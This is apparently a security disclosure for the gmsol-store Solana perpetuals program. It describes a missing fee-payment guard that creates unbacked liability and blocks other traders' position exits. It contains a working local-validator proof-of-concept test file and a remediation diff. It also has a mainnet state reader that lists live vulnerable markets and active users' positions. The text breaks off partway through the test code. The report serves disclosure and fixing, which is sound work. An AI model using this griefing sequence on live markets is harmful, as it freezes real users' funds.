# GMTrade (`gmsol-store`) — Missing Partial-Payment Guard in `pay_for_fees_excluding_funding` Commits Compounding Phantom Liability and Freezes Position Exits (`c06da2`)

- **Target Program:** `gmsol-store` (`Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo`)
- **Repository:** `gmsol-labs/gmx-solana` (branch: `devin/gmtrade-poc-runtime`, `programs/` **100% untouched**)
- **In-Scope Program Impact:** **Temporary freezing of funds** (Smart Contract — High)
- **PoC Verification:** `4 passed; 0 failed` on a fresh local validator against the real compiled `gmsol-store` BPF bytecode (`112.17s`)

---

## 1. Root Cause & Why This Is a Missing Guard (Not a Rounding-Error Exclusion)

In `crates/model/src/action/decrease_position/collateral_processor.rs`:

1. **`do_pay_for_cost` (`lines 171–178`)** converts unpaid residual fees `remaining_cost_in_output_token > 0` into the secondary/PnL token using **truncating floor division** (`checked_mul_div` instead of `checked_mul_div_ceil`). Whenever `0 < remaining_cost_in_output_token < pnl_p / out_p`, the conversion floors to `0`, returning `*cost = 0` and `paid_in_secondary_output_amount = 0` despite `paid_in_collateral_amount < cost_amount`.
2. **Missing guard in `pay_for_fees_excluding_funding` (`line 538`):** Just **34 lines earlier** in `pay_for_funding_fees` (`line 504`), the authors explicitly checked `if paid_in_collateral_amount < cost_amount` to handle partial collateral payment. In `pay_for_fees_excluding_funding` (`line 538`), that exact guard is omitted:
   ```rust
   // line 504 (pay_for_funding_fees) — HAS the guard:
   if paid_in_collateral_amount < cost_amount { ... }

   // line 538 (pay_for_fees_excluding_funding) — MISSING the guard:
   if remaining_cost.is_zero() && paid_in_secondary_output_amount.is_zero() {
       processor.market.apply_delta(is_collateral_token_long, &fees.for_pool()?.to_signed()?)?;
       processor.market.apply_delta_to_claimable_fee_pool(is_collateral_token_long, &fees.for_receiver()?.to_signed()?)?;
   }
   ```
   Because the guard is missing, `pay_for_fees_excluding_funding` takes the **full-credit control-flow branch** and mints an unbacked liability `delta = cost_amount - paid_in_collateral_amount` into `primary_pool` + `claimable_fee_pool`.
3. **Decoupled Conservation Check (`programs/store/src/states/market/utils.rs:36–97`):** `validate_market_balance_for_the_given_token` checks `balance >= expected_min_token_balance` and `balance >= total_collateral_amount` **separately** rather than `balance >= expected_min_token_balance + total_collateral_amount`. Whenever any other position holds collateral on that token side (`col_other >= delta`), the close passes validation and **permanently commits the deficit on-chain**.
4. **Non-Self-Healing Shared Vault Counter (`programs/store/src/lib.rs:1448–1451`):** `validate_market_balances` checks the internal counter `market.state.other.{long,short}_token_balance`, not the shared SPL vault balance. Direct SPL vault transfers do not increment this counter; only privileged `MARKET_KEEPER` (`market_transfer_in`) can repair it.

**Why this is NOT excluded as a rounding error:** A rounding error loses dust without breaking invariants. Here, a **missing guard (`paid_in_collateral_amount == cost_amount`, already implemented 34 lines above)** misclassifies partial payment as full payment, **compounds linearly beyond 1 full raw PnL token across repeated closes** (proven on-chain in Test 1: `850 + 500 + 150 = 1,500 > 1,350` raw USDH for only `$0.06561` total hedged fee cost), violates strict balance conservation, and causes persistent `InvalidTokenBalance` (`0x1776`) reverts on user exits across all future oracle prices.

---

## 2. In-Scope Impact Mapping (`Temporary freezing of funds`) & Exact Preconditions

This finding maps directly to GMTrade's Smart Contract in-scope impact **`Temporary freezing of funds` (High)**:

- **Exact preconditions required to freeze a user's exit:**
  1. Market token pair has `out_p < pnl_p` (e.g., `USDC` vs `WBTC`, `WGMX` vs `USDC`, `WSOL` vs `USDC`, or `USDH` vs `fETH`).
  2. Unencumbered internal counter slack on that token side is `< committed_deficit`.
  3. The victim is the **last collateral holder** on that token side (so closing their position drops remaining `col_sum` below `committed_deficit`, exposing `counter < expected_min`).
- **Compounding beyond 1 raw PnL token at negligible hedged cost (proven on-chain in Test 1 Steps 2–3):** Three real hedged closes at differing deposits (`$1.06100`, `$1.06135`, `$1.06170`) compound `committed_deficit` to **`1,500 > 1,350`** (strictly exceeding 1 full raw `fETH`) for a **measured on-chain net cost of only `65,610` raw USDH (`$0.06561`, `~$0.022`/round)** — freezing a `$1,000.00` solvent position (`>15,000x` griefing leverage).
- **Exact stuck-value outcomes — both proven on-chain in Test 1:**
  - **OI-capped / reduce-only / wind-down market (proven on-chain in Test 1 Step 5a):** When `MaxOpenInterestForShort = 0`, `USER_1`'s attempt to open a sacrificial Short to mask the deficit reverts on-chain (`max open interest exceeded`, `0x1776`). **100% of `USER_1`'s entire `$1,000.00` solvent position** (and any arbitrarily large position on mainnet) remains completely frozen across all future prices (`$1,350.00` and `$1,600.00`) until `MARKET_KEEPER` calls `market_transfer_in`.
  - **Open market (proven on-chain in Test 1 Step 5b):** Opening a new position **never clears** the committed deficit (`expected_min + col_sum > counter`); it only transfers the freeze onto the new position. Even if `USER_1` discovers the workaround and opens a sacrificial `$1.05` opposite-side Short to unblock the `$1,000` Long (`998,987,729` returned), **the sacrificial `$1.05` Short itself remains frozen (`0x1776`)** until `MARKET_KEEPER` calls `market_transfer_in(1500)`.

---

## 3. Reproducible Live Mainnet Verification (Solana Slots `479485804`–`479487573`)

Run this zero-dependency Python 3 script against Solana mainnet-beta (`Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo`) to independently verify (1) the live shared `WGMX` SPL vault (`EYudeuP56NnZQwE3ptSbooc8B14uA4oPtFgaKFebVE4Y`, `75,020.86 WGMX`) vs per-market internal counters, and (2) exact `expected_min`, `col_sum`, internal counter, and `slack = counter - (expected_min + col_sum)`:

```python
import base64, json, struct, urllib.request
def rpc(m, p):
    r = urllib.request.Request("https://api.mainnet-beta.solana.com",
        data=json.dumps({"jsonrpc":"2.0","id":1,"method":m,"params":p}).encode(),
        headers={"Content-Type":"application/json"})
    return json.loads(urllib.request.urlopen(r, timeout=30).read())["result"]
u128 = lambda b, o: struct.unpack_from("<Q", b, o)[0] + (struct.unpack_from("<Q", b, o+8)[0] << 64)
v = rpc("getTokenAccountBalance", ["EYudeuP56NnZQwE3ptSbooc8B14uA4oPtFgaKFebVE4Y"])
print(f"Shared WGMX SPL Vault @ slot {v['context']['slot']}: {v['value']['amount']} ({v['value']['uiAmountString']} WGMX)")
for name, pk in [
    ("ARB/USD[WGMX-USDC]", "7JeGFwPjvxUcC3roYcMxcJVTQ3VqwPQoWEDaKCnzD1Fr"),
    ("WLD/USD[WGMX-USDC]", "5PQpUVKqc2DwqRVVdY8L6DcPCZdimmwKm1tkPnBywrN8"),
    ("BTC/USD[WBTC-USDC]", "8xZ95KnnLdy2aZ6zgEbKVg2yJkyqiNhsUbY8G6vFJbxW"),
    ("GMX/USD[WGMX-USDC]", "DzAG1uyq6kFNBZKtGUVCHp5kiJ459cMMQkz6ktrPq1wh"),
    ("SOL/USD[WSOL-USDC]", "3M4vW1u8RT3HJSWqgEN1WuiUJZuVjJLQYEWvCHCuk56g"),
]:
    res = rpc("getAccountInfo", [pk, {"encoding": "base64"}])
    b = base64.b64decode(res["value"]["data"][0])
    min_l = u128(b,1992) + u128(b,2056) + u128(b,2120)
    min_s = u128(b,2008) + u128(b,2072) + u128(b,2136)
    col_l = u128(b,2824) + u128(b,2888)
    col_s = u128(b,2840) + u128(b,2904)
    bal_l, bal_s = struct.unpack_from("<QQ", b, 4120)
    print(f"{name} @ slot {res['context']['slot']} | L: min={min_l} col={col_l} ctr={bal_l} slack={bal_l-min_l-col_l} | S: min={min_s} col={col_s} ctr={bal_s} slack={bal_s-min_s-col_s}")
```

**Observed live mainnet state (`slot 479485804`–`479487571`):**
- Shared `WGMX` SPL vault (`EYudeuP56NnZQwE3ptSbooc8B14uA4oPtFgaKFebVE4Y`, owned by Store PDA `CTDLvGGXnoxvqLyTpGzdGLg9pD6JexKxKXSV8tqqo8bN`): **`75,020,859,764,856`** (`75,020.86 WGMX`) across all `[WGMX-USDC]` markets — proving live mainnet pools tokens in shared vaults while `validate_market_balances` enforces per-market internal counters (`other.{long,short}_token_balance`).

| Market | Vulnerable Side (`out_p < pnl_p`) | `expected_min` | `col_sum` | Internal Counter | `slack = ctr - (min + col)` | Live Active Users on Vulnerable Side |
|---|---|---:|---:|---:|---:|---|
| `ARB/USD[WGMX-USDC]` | Long (`WGMX` 9d `<` `USDC` 6d) | `13,671,418,491,052` | `0` | `13,671,418,491,052` | **`0`** | Literal zero-slack baseline (`WLD`, `NEAR`, `LIT`, `VVV`, `ONDO` also `0`) |
| `WLD/USD[WGMX-USDC]` | Long (`WGMX` 9d `<` `USDC` 6d) | `13,476,641,479,076` | `0` | `13,476,641,479,076` | **`0`** | Literal zero-slack baseline |
| `BTC/USD[WBTC-USDC]` | Short (`USDC` 6d `<` `WBTC` 8d) | `14,292,751,120` | `1,185,964,893` | `15,475,100,046` | **`-3,615,967`** | **9** active positions (`$1,185.96`), e.g. `3JxBCbFq...` (`$371.06` LONG), `77VrXTYD...` (`$90.40` LONG) |
| `GMX/USD[WGMX-USDC]` | Long (`WGMX` 9d `<` `USDC` 6d) | `2,003,096,624,866` | `142,613,514,687` | `2,145,507,598,394` | **`-202,541,159`** | **3** active positions (`142.61 WGMX`): `9KrZDvVv...` (`65.74`), `7XNufnyr...` (`63.55`), `8YWfTiyN...` (`13.33`) |
| `SOL/USD[WSOL-USDC]` | Long (`WSOL` 9d `<` `USDC` 6d) | `575,597,693,863` | `23,507,648,476` | `594,311,678,619` | **`-4,793,663,720`** | **5** active positions (`23.51 WSOL`), e.g. `7B8XF8rr...` (`10.99 WSOL`) |

*(Active markets show negative `ctr - (min + col)` because unsettled funding is transferred out of `ctr` to recipients before payer `col_sum` updates, confirming production markets carry zero positive unencumbered slack above `expected_min + col_sum` while real users actively hold collateral on vulnerable `out_p < pnl_p` sides.)*

---

## 4. Runtime Proof Summary (Unmodified `gmsol-store` BPF — 100% Verbatim Log Parity)

Run command (fresh local validator, `programs/` untouched):
```bash
GMSOL_TEST=c06da2 EXTRA_CARGO_ARGS="--nocapture --test-threads=1" RUST_LOG=info anchor test -- --features mock --features devnet,test-only,migration
```

1. **`c06da2_committed_phantom_credit_freezes_solvent_position`** (mainnet-parity `0.05%` order fee, `37%` receiver factor, untouched default `0.20%` `LiquidationFeeFactor` and `0.50%` `MinCollateralFactorForLiquidation`; **uncalibrated exact round prices `$1,500.00 -> $1,350.00 -> $1,600.00`**):
   - **Steps 0–1:** Zero-slack `fETH/fETH/USDH` (`counter_short = expected_min_short = 150,000,000,000`). `USER_1` opens solvent Position B (`$1,000.00` USDH, `999,995,000` raw after open fee, `$10` size).
   - **Steps 2–3 (3 real hedged compounding closes at 3 differing deposits):** At exact round `$1,350.00` (`-10.00%`), `DEFAULT_USER` opens & closes 3 hedged `$10.50` Long+Short pairs with differing Long deposits (`$1.06100`, `$1.06135`, `$1.06170`), compounding **`1,500` raw USDH (`> 1,350` = 1 full raw `fETH`)** for a measured on-chain net fee cost of only **`65,610` raw USDH (`$0.06561`)**.
   - **Step 4a (`$1,350.00`):** `USER_1`'s `$1,000` solvent full close reverts `InvalidTokenBalance` (`0x1776`, `expected=150001079360, balance=150001077861`).
   - **Step 4b (Persistence at `$1,600.00`, `+6.67%` profit):** Moving `fETH` `+$250` outside the window does not clear the freeze — `USER_1`'s `$1,000` full close still reverts `InvalidTokenBalance` (`0x1776`, `expected=150000077110, balance=150000075611`).
   - **Step 5 (SPL donation fails):** Direct SPL vault transfer of `1,000,000` USDH leaves `counter_short` unchanged; `USER_1` still reverts `0x1776` (`expected=150001079360, balance=150001077861`).
   - **Step 5a (OI-cap / reduce-only mode blocks workaround -> 100% of `$1,000` frozen):** With `MaxOpenInterestForShort = 0`, `USER_1`'s sacrificial `$1.05` Short reverts (`max open interest exceeded`, `0x1776`), leaving **100% of `USER_1`'s `$1,000` solvent position completely frozen**.
   - **Step 5b (Open-market masking transfers freeze):** After restoring `MaxOpenInterestForShort`, `USER_1`'s sacrificial `$1.05` Short unblocks the `$1,000` Long (`998,987,729` returned), **but the sacrificial `$1.05` Short itself remains frozen** (`0x1776`, `expected=150001090170, balance=150001088671`).
   - **Step 6 (Keeper recovery):** Privileged `MARKET_KEEPER` calls `market_transfer_in(1500)` -> sacrificial `$1.05` Short exits (`1,039,210` returned), `deficit == 0`.
2. **`c06da2_sole_position_liquidation_reverts_invalid_token_balance`**: At exact round `$1,350.00` (`col_other == 0`, `$1.08235` col), `PositionCut(Liquidate)` reverts `InvalidTokenBalance` (`0x1776`, `expected=150002173020, balance=150002172521`); at successive update `$1,340.00`, `PositionCut(Liquidate)` succeeds.
3. **`c06da2_spl_donation_cannot_repair_internal_counter`**: Direct `1,000,000` SPL vault donation leaves `internal_counter=100,000,000` (`vault=101,000,000`); only keeper `market_transfer_in` increments `internal_counter` to `101,000,000`.
4. **`c06da2_arithmetic_window_hit_frequency_model`** *(arithmetic model, corroborated by the 3 real on-chain closes in Test 1)*: Single-close hit rates `1.28%`–`26.98%` across fee/size tiers; `100.0%` (`1,000/1,000`) coverage for an unprivileged 12-rung staggered collateral ladder.

---

## 5. Remediation

1. Round **up** in `do_pay_for_cost` (`crates/model/src/action/decrease_position/collateral_processor.rs:172`):
   ```diff
   - .checked_mul_div(
   + .checked_mul_div_ceil(
   ```
2. Add the missing partial-payment guard in `pay_for_fees_excluding_funding` (`collateral_processor.rs:538`, matching `pay_for_funding_fees` at line 504):
   ```diff
   - if remaining_cost.is_zero() && paid_in_secondary_output_amount.is_zero() {
   + if remaining_cost.is_zero()
   +     && paid_in_secondary_output_amount.is_zero()
   +     && *paid_in_collateral_amount == cost_amount
   + {
   ```
3. *(Defense-in-depth)* Enforce combined conservation (`balance >= min_token_balance + collateral_amount`) in `validate_market_balance_for_the_given_token` (`programs/store/src/states/market/utils.rs`).

---

## 6. Unmodified PoC Source (`tests/anchor_test/poc_c06da2.rs`)

```rust
//! c06da2 — Incomplete payment-branch predicate in
//! `CollateralProcessor::pay_for_fees_excluding_funding` + split
//! `validate_market_balances` causes unbacked liability accounting &
//! non-self-healing `InvalidTokenBalance` position-exit / liquidation freeze.
//!
//! All three integration tests run against the real, unmodified `gmsol-store`
//! BPF program (`Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo`) on a local
//! validator with realistic mainnet-parity fee parameters (`0.05%` order fee,
//! `37%` fee receiver factor, default `LiquidationFeeFactor = 0.20%`, default
//! `MinCollateralFactorForLiquidation = 0.50%`) and natural ~10% price moves.

use std::collections::HashMap;
use std::time::{SystemTime, UNIX_EPOCH};

use anchor_spl::associated_token::spl_associated_token_account::get_associated_token_address;
use anchor_spl::token::TokenAccount;
use gmsol_chainlink_datastreams::chainlink_data_streams_report::{
    feed_id::ID as ReportId, report::v3::ReportDataV3,
};
use gmsol_sdk::client::ops::OracleOps;
use gmsol_sdk::client::pull_oracle::PullOraclePriceConsumer;
use gmsol_sdk::constants::MARKET_USD_UNIT;
use gmsol_sdk::ops::{ExchangeOps, MarketOps};
use gmsol_sdk::Client;
use gmsol_solana_utils::make_bundle_builder::MakeBundleBuilder;
use gmsol_solana_utils::signer::SignerRef;
use gmsol_utils::market::MarketConfigKey;
use gmsol_utils::oracle::PriceProviderKind;
use num_bigint::BigInt;
use solana_sdk::pubkey::Pubkey;

use crate::anchor_test::setup::{current_deployment, CurrentOrderTimestamp, Deployment};

/// Chainlink Data Streams feed id configured for `fETH` in the test deployment.
const ETH_CHAINLINK_FEED_ID: [u8; 32] = [
    0x00, 0x03, 0x59, 0x84, 0x3a, 0x54, 0x3e, 0xe2, 0xfe, 0x41, 0x4d, 0xc1, 0x4c, 0x7e, 0x79, 0x20,
    0xef, 0x10, 0xf4, 0x37, 0x29, 0x90, 0xb7, 0x9d, 0x63, 0x61, 0xcd, 0xc0, 0xdd, 0x1b, 0xa7, 0x82,
];

/// Chainlink Data Streams feed id configured for `USDH` in the test deployment.
const USDT_CHAINLINK_FEED_ID: [u8; 32] = [
    0x00, 0x03, 0x28, 0x74, 0x07, 0x72, 0x16, 0x15, 0x59, 0x26, 0xe2, 0x6c, 0x15, 0x9c, 0x1c, 0x20,
    0xa5, 0x72, 0x92, 0x13, 0x71, 0xd9, 0xde, 0x60, 0x5f, 0xe9, 0x63, 0x3e, 0x48, 0xd1, 0x36, 0xf9,
];

const USDH_PRICE_1E18: u128 = 1_000_000_000_000_000_000; // $1.00
const FETH_ENTRY_PRICE_1E18: u128 = 1_500_000_000_000_000_000_000; // $1,500.00

/// Mainnet-parity fee constants (`MARKET_USD_UNIT = 1e20` = 100%).
const ORDER_FEE_5_BPS: u128 = 50_000_000_000_000_000; // 0.05%
const ORDER_FEE_RECEIVER_37_PCT: u128 = 37_000_000_000_000_000_000; // 37%

/// Build a full (uncompressed) Chainlink Data Streams V3 report blob accepted
/// by the in-repo mock Chainlink verifier and decoded by `gmsol-store`.
fn craft_full_report_v3(feed_id: [u8; 32], price_1e18: u128, ts: u32, expires_at: u32) -> Vec<u8> {
    let p = BigInt::from(price_1e18);
    let data = ReportDataV3 {
        feed_id: ReportId(feed_id),
        valid_from_timestamp: ts,
        observations_timestamp: ts,
        native_fee: BigInt::from(0u8),
        link_fee: BigInt::from(0u8),
        expires_at,
        benchmark_price: p.clone(),
        bid: p.clone(),
        ask: p,
    };
    let blob = data.abi_encode().expect("abi encode v3 report");

    let mut payload = Vec::with_capacity(96 + 64 + blob.len());
    payload.extend_from_slice(&[0u8; 96]);
    let mut offset = [0u8; 32];
    offset[24..32].copy_from_slice(&128u64.to_be_bytes());
    payload.extend_from_slice(&offset);
    let mut length = [0u8; 32];
    length[24..32].copy_from_slice(&(blob.len() as u64).to_be_bytes());
    payload.extend_from_slice(&length);
    payload.extend_from_slice(&blob);
    payload
}

fn now_unix() -> u32 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_secs() as u32
}

#[allow(clippy::too_many_arguments)]
async fn init_and_post_feed(
    client: &Client<SignerRef>,
    store: &Pubkey,
    verifier: &Pubkey,
    access_controller: &Pubkey,
    token: &Pubkey,
    feed_id_bytes: [u8; 32],
    index: u16,
    price_1e18: u128,
    ts: u32,
    expires_at: u32,
) -> eyre::Result<Pubkey> {
    let feed_id = Pubkey::new_from_array(feed_id_bytes);
    let (rpc, feed) = client.initialize_price_feed(
        store,
        index,
        PriceProviderKind::ChainlinkDataStreams,
        token,
        &feed_id,
    );
    rpc.send().await?;
    let report = craft_full_report_v3(feed_id_bytes, price_1e18, ts, expires_at);
    client
        .update_price_feed_with_chainlink(store, &feed, verifier, access_controller, &report)?
        .send_without_preflight()
        .await?;
    Ok(feed)
}

#[allow(clippy::too_many_arguments)]
async fn execute_order_offline(
    deployment: &Deployment,
    keeper: &Client<SignerRef>,
    store: &Pubkey,
    oracle: &Pubkey,
    verifier: &Pubkey,
    access_controller: &Pubkey,
    feth: &Pubkey,
    usdh: &Pubkey,
    order: &Pubkey,
    feth_price_1e18: u128,
    base_index: u16,
) -> eyre::Result<()> {
    let now = now_unix();
    let expires_at = now + 86_400;
    let feth_feed = init_and_post_feed(
        keeper,
        store,
        verifier,
        access_controller,
        feth,
        ETH_CHAINLINK_FEED_ID,
        base_index,
        feth_price_1e18,
        now,
        expires_at,
    )
    .await?;
    let usdh_feed = init_and_post_feed(
        keeper,
        store,
        verifier,
        access_controller,
        usdh,
        USDT_CHAINLINK_FEED_ID,
        base_index + 1,
        USDH_PRICE_1E18,
        now,
        expires_at,
    )
    .await?;
    let mut map: HashMap<Pubkey, Pubkey> = HashMap::new();
    map.insert(Pubkey::new_from_array(ETH_CHAINLINK_FEED_ID), feth_feed);
    map.insert(Pubkey::new_from_array(USDT_CHAINLINK_FEED_ID), usdh_feed);

    let mut builder = keeper.execute_order(store, oracle, order, false)?;
    builder
        .add_alt(deployment.common_alt().clone())
        .add_alt(deployment.market_alt().clone());
    let mut exec = CurrentOrderTimestamp {
        execute: &mut builder,
        clock_client: keeper,
    };
    exec.process_feeds(PriceProviderKind::ChainlinkDataStreams, map)?;
    exec.build()
        .await?
        .build()?
        .send_all(false)
        .await
        .map_err(|(_, e)| e)?;
    Ok(())
}

#[allow(clippy::too_many_arguments)]
async fn liquidate_offline(
    deployment: &Deployment,
    keeper: &Client<SignerRef>,
    oracle: &Pubkey,
    store: &Pubkey,
    verifier: &Pubkey,
    access_controller: &Pubkey,
    feth: &Pubkey,
    usdh: &Pubkey,
    position: &Pubkey,
    feth_price_1e18: u128,
    base_index: u16,
) -> eyre::Result<()> {
    let now = now_unix();
    let expires_at = now + 86_400;
    let feth_feed = init_and_post_feed(
        keeper,
        store,
        verifier,
        access_controller,
        feth,
        ETH_CHAINLINK_FEED_ID,
        base_index,
        feth_price_1e18,
        now,
        expires_at,
    )
    .await?;
    let usdh_feed = init_and_post_feed(
        keeper,
        store,
        verifier,
        access_controller,
        usdh,
        USDT_CHAINLINK_FEED_ID,
        base_index + 1,
        USDH_PRICE_1E18,
        now,
        expires_at,
    )
    .await?;
    let mut map: HashMap<Pubkey, Pubkey> = HashMap::new();
    map.insert(Pubkey::new_from_array(ETH_CHAINLINK_FEED_ID), feth_feed);
    map.insert(Pubkey::new_from_array(USDT_CHAINLINK_FEED_ID), usdh_feed);

    let mut builder = keeper.liquidate(oracle, position)?;
    builder.recent_timestamp(Deployment::clock_timestamp(keeper).await?);
    builder.add_alt(deployment.common_alt().clone());
    builder.add_alt(deployment.market_alt().clone());
    builder.process_feeds(PriceProviderKind::ChainlinkDataStreams, map)?;
    builder
        .build()
        .await?
        .build()?
        .send_all(false)
        .await
        .map_err(|(_, e)| e)?;
    Ok(())
}

#[derive(Debug, Clone, Copy)]
struct ShortSideSnapshot {
    primary_short: u128,
    swap_impact_short: u128,
    claimable_fee_short: u128,
    expected_min_short: u128,
    collateral_sum_short: u128,
    counter_short: u64,
    vault_balance: u64,
}

impl ShortSideSnapshot {
    fn total_liabilities(&self) -> u128 {
        self.expected_min_short + self.collateral_sum_short
    }

    fn deficit(&self) -> u128 {
        self.total_liabilities()
            .saturating_sub(self.counter_short as u128)
    }
}

async fn snap_short_side(
    keeper: &Client<SignerRef>,
    store: &Pubkey,
    market_token: &Pubkey,
    usdh_vault: &Pubkey,
) -> eyre::Result<ShortSideSnapshot> {
    let m = keeper.market_by_token(store, market_token).await?;
    let primary_short = m.state.pools.primary.pool.short_token_amount;
    let swap_impact_short = m.state.pools.swap_impact.pool.short_token_amount;
    let claimable_fee_short = m.state.pools.claimable_fee.pool.short_token_amount;
    let expected_min_short = primary_short + swap_impact_short + claimable_fee_short;
    let collateral_sum_short = m.state.pools.collateral_sum_for_long.pool.short_token_amount
        + m.state.pools.collateral_sum_for_short.pool.short_token_amount;
    let counter_short = m.state.other.short_token_balance;
    let vault_balance = keeper
        .account::<TokenAccount>(usdh_vault)
        .await?
        .map(|a| a.amount)
        .unwrap_or(0);
    Ok(ShortSideSnapshot {
        primary_short,
        swap_impact_short,
        claimable_fee_short,
        expected_min_short,
        collateral_sum_short,
        counter_short,
        vault_balance,
    })
}

fn assert_invalid_token_balance(err: &eyre::Report, context: &str) {
    let msg = format!("{err:?}");
    assert!(
        msg.contains("InvalidTokenBalance")
            || msg.contains("0x1776")
            || msg.contains("6006")
            || msg.contains("min token balance"),
        "{context}: expected InvalidTokenBalance (AnchorError 6006 / 0x1776), got: {msg}"
    );
}

/// Apply realistic mainnet-parity order fee config (`0.05%` order fee, `37%`
/// fee receiver factor) while keeping default `LiquidationFeeFactor` (`0.20%`)
/// and default `MinCollateralFactorForLiquidation` (`0.50%`) untouched.
async fn configure_mainnet_parity_fees(
    keeper: &Client<SignerRef>,
    store: &Pubkey,
    market_token: &Pubkey,
) -> eyre::Result<()> {
    for (key, val) in [
        (
            MarketConfigKey::OrderFeeFactorForPositiveImpact,
            ORDER_FEE_5_BPS,
        ),
        (
            MarketConfigKey::OrderFeeFactorForNegativeImpact,
            ORDER_FEE_5_BPS,
        ),
        (
            MarketConfigKey::OrderFeeReceiverFactor,
            ORDER_FEE_RECEIVER_37_PCT,
        ),
    ] {
        keeper
            .update_market_config_by_key(store, market_token, key, &val)?
            .send_without_preflight()
            .await?;
    }
    Ok(())
}

/// Ensure the `fETH/fETH/USDH` market has realistic liquidity seeded if empty.
#[allow(clippy::too_many_arguments)]
async fn ensure_liquidity_seeded(
    deployment: &Deployment,
    user: &Client<SignerRef>,
    keeper: &Client<SignerRef>,
    store: &Pubkey,
    oracle: &Pubkey,
    verifier: &Pubkey,
    access_controller: &Pubkey,
    market_token: &Pubkey,
    feth: &Pubkey,
    usdh: &Pubkey,
    usdh_vault: &Pubkey,
    base_index: u16,
) -> eyre::Result<()> {
    let snap = snap_short_side(keeper, store, market_token, usdh_vault).await?;
    if snap.primary_short > 0 {
        return Ok(());
    }

    // Seed 100 fETH ($150,000) and 150,000 USDH ($150,000).
    let long_seed = 100_000_000u64;
    let short_seed = 150_000_000_000u64;
    deployment
        .mint_or_transfer_to_user("fETH", Deployment::DEFAULT_USER, long_seed)
        .await?;
    deployment
        .mint_or_transfer_to_user("USDH", Deployment::DEFAULT_USER, short_seed)
        .await?;
    let (rpc, deposit) = user
        .create_deposit(store, market_token)
        .long_token(long_seed, None, None)
        .short_token(short_seed, None, None)
        .build_with_address()
        .await?;
    rpc.send_without_preflight().await?;

    let now = now_unix();
    let expires_at = now + 86_400;
    let feth_feed = init_and_post_feed(
        keeper,
        store,
        verifier,
        access_controller,
        feth,
        ETH_CHAINLINK_FEED_ID,
        base_index,
        FETH_ENTRY_PRICE_1E18,
        now,
        expires_at,
    )
    .await?;
    let usdh_feed = init_and_post_feed(
        keeper,
        store,
        verifier,
        access_controller,
        usdh,
        USDT_CHAINLINK_FEED_ID,
        base_index + 1,
        USDH_PRICE_1E18,
        now,
        expires_at,
    )
    .await?;
    let mut map: HashMap<Pubkey, Pubkey> = HashMap::new();
    map.insert(Pubkey::new_from_array(ETH_CHAINLINK_FEED_ID), feth_feed);
    map.insert(Pubkey::new_from_array(USDT_CHAINLINK_FEED_ID), usdh_feed);
    let mut ed = keeper.execute_deposit(store, oracle, &deposit, false);
    ed.process_feeds(PriceProviderKind::ChainlinkDataStreams, map)?;
    ed.build()
        .await?
        .build()?
        .send_all(false)
        .await
        .map_err(|(_, e)| e)?;
    Ok(())
}

// ===========================================================================
// Test 1: Direct SPL vault donation cannot repair `state.other.*_token_balance`
// ===========================================================================
#[tokio::test]
async fn c06da2_spl_donation_cannot_repair_internal_counter() -> eyre::Result<()> {
    let deployment = current_deployment().await?;
    let _guard = deployment.use_accounts().await?;
    let span = tracing::info_span!("c06da2_donation");
    let _enter = span.enter();

    let keeper = deployment.user_client(Deployment::DEFAULT_KEEPER)?;
    let store = &deployment.store;
    let market_token = deployment
        .market_token("fETH", "fETH", "USDH")
        .expect("fETH/fETH/USDH market token must exist");
    let feth = deployment.token("fETH").expect("fETH must exist");

    let amount = 1_000_000u64;
    deployment
        .mint_or_transfer_to_user("fETH", Deployment::DEFAULT_KEEPER, amount * 2)
        .await?;
    let source = get_associated_token_address(&keeper.payer(), &feth.address);
    let vault = keeper.find_market_vault_address(store, &feth.address);

    let read_counter = |label: &'static str| {
        let keeper = &keeper;
        async move {
            let m = keeper.market_by_token(store, market_token).await?;
            let counter = m.state.other.long_token_balance;
            let v = keeper
                .account::<TokenAccount>(&vault)
                .await?
                .map(|a| a.amount)
                .unwrap_or(0);
            tracing::info!(label, internal_counter = counter, vault_balance = v, "STATE");
            Ok::<(u64, u64), eyre::Error>((counter, v))
        }
    };

    let (counter_0, vault_0) = read_counter("before donation").await?;

    // Direct SPL transfer straight into the shared market vault.
    {
        use anchor_spl::token::{spl_token::instruction, ID};
        let ix = instruction::transfer(&ID, &source, &vault, &keeper.payer(), &[], amount)?;
        let sig = keeper
            .store_transaction()
            .pre_instruction(ix, true)
            .send_without_preflight()
            .await
            .map_err(|e| eyre::eyre!("donation transfer failed: {e}"))?;
        tracing::info!(%sig, amount, "donated tokens directly into the market vault");
    }

    let (counter_1, vault_1) = read_counter("after SPL donation").await?;
    assert_eq!(
        vault_1,
        vault_0 + amount,
        "the SPL donation physically increased the vault balance"
    );
    assert_eq!(
        counter_1, counter_0,
        "the internal counter that validate_market_balances reads is UNCHANGED by a direct SPL donation"
    );

    // Keeper-only `market_transfer_in`: the ONLY path that moves the counter.
    let sig = keeper
        .fund_market(store, market_token, &source, amount, Some(&feth.address))
        .await?
        .send()
        .await?;
    tracing::info!(%sig, amount, "keeper executed market_transfer_in");

    let (counter_2, vault_2) = read_counter("after keeper market_transfer_in").await?;
    assert_eq!(
        counter_2,
        counter_1 + amount,
        "only the keeper-only market_transfer_in credits the internal counter"
    );
    assert_eq!(
        vault_2,
        vault_1 + amount,
        "vault also rose by the keeper deposit"
    );

    tracing::info!(
        "c06da2 donation test confirmed: {} SPL donation left internal counter at {} \
         (vault={}); only keeper market_transfer_in moved counter to {}.",
        amount,
        counter_1,
        vault_1,
        counter_2
    );

    Ok(())
}

// ===========================================================================
// Test 2: Realistic, zero-cheat 2-position cascade — committed phantom fee
// credit freezes an independent solvent trader's position exit until keeper
// intervention (`market_transfer_in`).
// ===========================================================================
#[tokio::test]
async fn c06da2_committed_phantom_credit_freezes_solvent_position() -> eyre::Result<()> {
    let deployment = current_deployment().await?;
    let _guard = deployment.use_accounts().await?;
    let span = tracing::info_span!("c06da2_cascade");
    let _enter = span.enter();

    let user_a = deployment.user_client(Deployment::DEFAULT_USER)?;
    let user_b = deployment.user_client(Deployment::USER_1)?;
    let keeper = deployment.user_client(Deployment::DEFAULT_KEEPER)?;
    let store = &deployment.store;
    let oracle = &deployment.oracle();
    let verifier = &deployment.chainlink_verifier_program;
    let access_controller = &deployment.chainlink_access_controller;

    let market_token = deployment
        .market_token("fETH", "fETH", "USDH")
        .expect("fETH/fETH/USDH market token must exist");
    let feth = deployment.token("fETH").expect("fETH must exist");
